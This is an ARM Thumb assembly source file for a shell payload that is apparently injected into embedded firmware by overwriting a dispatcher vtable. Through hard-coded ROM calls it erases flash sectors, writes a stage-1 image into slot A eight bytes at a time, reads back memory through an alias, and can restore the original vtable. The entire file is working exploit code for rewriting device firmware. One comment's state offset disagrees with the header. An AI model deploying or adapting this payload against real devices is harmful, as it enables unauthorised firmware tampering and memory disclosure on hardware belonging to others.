/*
 * G2 bulk gate: write the stage-1 image into slot A, 8 bytes per request.
 *
 * The 2021 dispatcher calls the vtable gate with only the first 9-byte frame,
 * so a request carries at most 9 bytes.  This shell therefore keeps a cursor
 * in SRAM and accepts exactly:
 *
 *   'M' '6' 'B' + offset u32 + pad(2)   arm; cursor = 0x2000 + offset
 *   'M' '6' 'E' + pad(6)                erase the 4 KiB sector at the cursor
 *   'W' + 8 data bytes                  program 8 bytes, advance the cursor
 *   'M' '6' 'D' + addr u32 + len u16    alias read (verification)
 *   'M' '6' 'S' + pad(6)                restore the real vtable
 *
 * The cursor and the arm flag live at BUF+0x280/0x284.  Every write is
 * checked against the hard-coded image window 0x2000..0xE190; erase is
 * 4 KiB-aligned inside the same window.  No other address can be touched.
 *
 * Build:
 *   arm-zephyr-eabi-as -mcpu=cortex-m33 -mthumb -o bulk_shell.o bulk_shell.S
 *   arm-zephyr-eabi-objcopy -O binary -j .text bulk_shell.o bulk_shell.bin
 */

    .syntax unified
    .thumb
    .section .text
    .global _start

    .equ IMG_START, 0x002000
    /* Default is the G2 image.  Assemble with --defsym IMG_SIZE=<n> for a
     * different stage-1 window; IMG_END follows automatically. */
    .ifndef IMG_SIZE
    .equ IMG_SIZE,  49552
    .endif
    .equ IMG_END,   IMG_START + IMG_SIZE

_start:
    mov     r12, sp
    push    {r4-r11, lr}
    sub     sp, #4
    mov     r8, r12
    mov     r9, r0
    mov     r10, r7
    mov     r11, r6

    ldrb    r0, [r8, #40]
    cmp     r0, #3
    bne     real_gate
    ldr     r4, [r8, #64]
    ldr     r5, [r8, #68]
    cmp     r5, #3
    blo     real_gate
    movw    r0, #0x0000
    movt    r0, #0x2000
    cmp     r4, r0
    blo     real_gate
    movw    r0, #0x0000
    movt    r0, #0x2008
    cmp     r4, r0
    bhs     real_gate

    ldrb    r0, [r4]
    cmp     r0, #0x57               @ 'W' fast path: 8 data bytes
    beq     write_block
    cmp     r0, #0x4d               @ 'M'
    bne     real_gate
    ldrb    r0, [r4, #1]
    cmp     r0, #0x36               @ '6'
    bne     real_gate
    ldrb    r0, [r4, #2]
    cmp     r0, #0x53               @ 'S'
    beq     restore_vt
    cmp     r0, #0x44               @ 'D'
    beq     flash_read
    cmp     r0, #0x42               @ 'B'
    beq     begin_image
    cmp     r0, #0x45               @ 'E'
    beq     erase_sector
    b       real_gate

@ ---------------------------------------------------------------------------
@ state helpers: r11 = state base (BUF+0x280)
@ ---------------------------------------------------------------------------
state_base:
    movw    r11, #0xbad4
    movt    r11, #0x2005             @ BUF + 0x288
    bx      lr

@ ---------------------------------------------------------------------------
@ 'B': arm and set the cursor to IMG_START + offset.
@ ---------------------------------------------------------------------------
begin_image:
    ldrb    r6, [r4, #3]
    ldrb    r0, [r4, #4]
    lsls    r0, r0, #8
    orr     r6, r0
    ldrb    r0, [r4, #5]
    lsls    r0, r0, #16
    orr     r6, r0
    ldrb    r0, [r4, #6]
    lsls    r0, r0, #24
    orr     r6, r0
    movw    r3, #:lower16:IMG_SIZE
    movt    r3, #:upper16:IMG_SIZE
    cmp     r6, r3
    bhs     real_gate
    tst     r6, #7
    bne     real_gate
    movw    r3, #0x2000
    movt    r3, #0x0000
    add     r6, r6, r3
    bl      state_base
    str     r6, [r11]
    movw    r3, #0xa5a5
    movt    r3, #0x5a5a
    str     r3, [r11, #4]
    movs    r0, #1
    b       ret

@ ---------------------------------------------------------------------------
@ 'E': erase the 4 KiB sector at the cursor.
@ ---------------------------------------------------------------------------
erase_sector:
    bl      state_base
    ldr     r6, [r11]
    ldr     r0, [r11, #4]
    movw    r3, #0xa5a5
    movt    r3, #0x5a5a
    cmp     r0, r3
    bne     real_gate
    movw    r3, #0x0fff
    tst     r6, r3
    bne     real_gate
    movw    r3, #0x2000
    movt    r3, #0x0000
    cmp     r6, r3
    blo     real_gate
    movw    r3, #:lower16:IMG_END
    movt    r3, #:upper16:IMG_END
    cmp     r6, r3
    bhs     real_gate
    mov     r0, r6
    movw    r3, #0x1a23
    movt    r3, #0x000d             @ 0xd1a22, thumb
    blx     r3
    movs    r0, #1
    b       ret

@ ---------------------------------------------------------------------------
@ 'W' + 8 bytes: program at the cursor.
@ ---------------------------------------------------------------------------
write_block:
    cmp     r5, #9
    bne     real_gate
    bl      state_base
    ldr     r6, [r11]
    ldr     r0, [r11, #4]
    movw    r3, #0xa5a5
    movt    r3, #0x5a5a
    cmp     r0, r3
    bne     real_gate
    add     r0, r6, #8
    movw    r3, #:lower16:IMG_END
    movt    r3, #:upper16:IMG_END
    cmp     r0, r3
    bhi     real_gate
    mov     r0, r6
    add     r1, r4, #1
    movs    r2, #8
    movw    r3, #0x19f1
    movt    r3, #0x000d             @ 0xd19f0, thumb
    blx     r3
    add     r6, r6, #8
    str     r6, [r11]
    movs    r0, #1
    b       ret

@ ---------------------------------------------------------------------------
@ 'D': alias read for read-back verification.
@ ---------------------------------------------------------------------------
flash_read:
    cmp     r5, #9
    blo     real_gate
    ldrb    r6, [r4, #3]
    ldrb    r0, [r4, #4]
    lsls    r0, r0, #8
    orr     r6, r0
    ldrb    r0, [r4, #5]
    lsls    r0, r0, #16
    orr     r6, r0
    ldrb    r0, [r4, #6]
    lsls    r0, r0, #24
    orr     r6, r0
    ldrb    r7, [r4, #7]
    ldrb    r0, [r4, #8]
    lsls    r0, r0, #8
    orr     r7, r0
    movw    r3, #0x03f8
    cmp     r7, r3
    bls     1f
    mov     r7, r3
1:  cbnz    r7, 2f
    mov     r7, r3
2:
    movw    r3, #0x0000
    movt    r3, #0x0200
    cmp     r6, r3
    bhs     real_gate
    add     r0, r6, r7
    cmp     r0, r3
    bls     3f
    sub     r7, r3, r6
    cbnz    r7, 3f
    b       real_gate
3:
    sub     sp, #1024
    movs    r0, #0x4d
    strb    r0, [sp]
    movs    r0, #0x36
    strb    r0, [sp, #1]
    movs    r0, #0x44
    strb    r0, [sp, #2]
    movs    r0, #0x31
    strb    r0, [sp, #3]
    str     r6, [sp, #4]
    movw    r1, #0x0000
    movt    r1, #0x3600
    add     r1, r1, r6
    add     r0, sp, #8
    mov     r2, r7
    movw    r3, #0x96d3
    movt    r3, #0x0014
    blx     r3
    movw    r11, #0x0400
    b       send_buf

send_buf:
    sub     sp, #16
    add     r1, r7, #8
    str     r1, [sp]
    movs    r1, #0
    str     r1, [sp, #4]
    str     r1, [sp, #8]
    mov     r0, r10
    mov     r1, r9
    movs    r2, #0x32
    add     r3, sp, #16
    movw    r12, #0x16e1
    movt    r12, #0x0005
    blx     r12
    add     sp, #16
    add     sp, r11
    movs    r0, #1
    b       ret

restore_vt:
    bl      state_base
    movs    r0, #0
    str     r0, [r11, #4]           @ disarm
    movw    r3, #0xbc14
    movt    r3, #0x2005             @ CH + 0x120
    movw    r1, #0xdc38
    movt    r1, #0x2000             @ real vtable
    str     r1, [r3]
    movs    r0, #1
    b       ret

real_gate:
    mov     r0, r9
    movw    r3, #0x32a5
    movt    r3, #0x0001             @ 0x132a4
    blx     r3

ret:
    add     sp, #4
    pop     {r4-r11, pc}
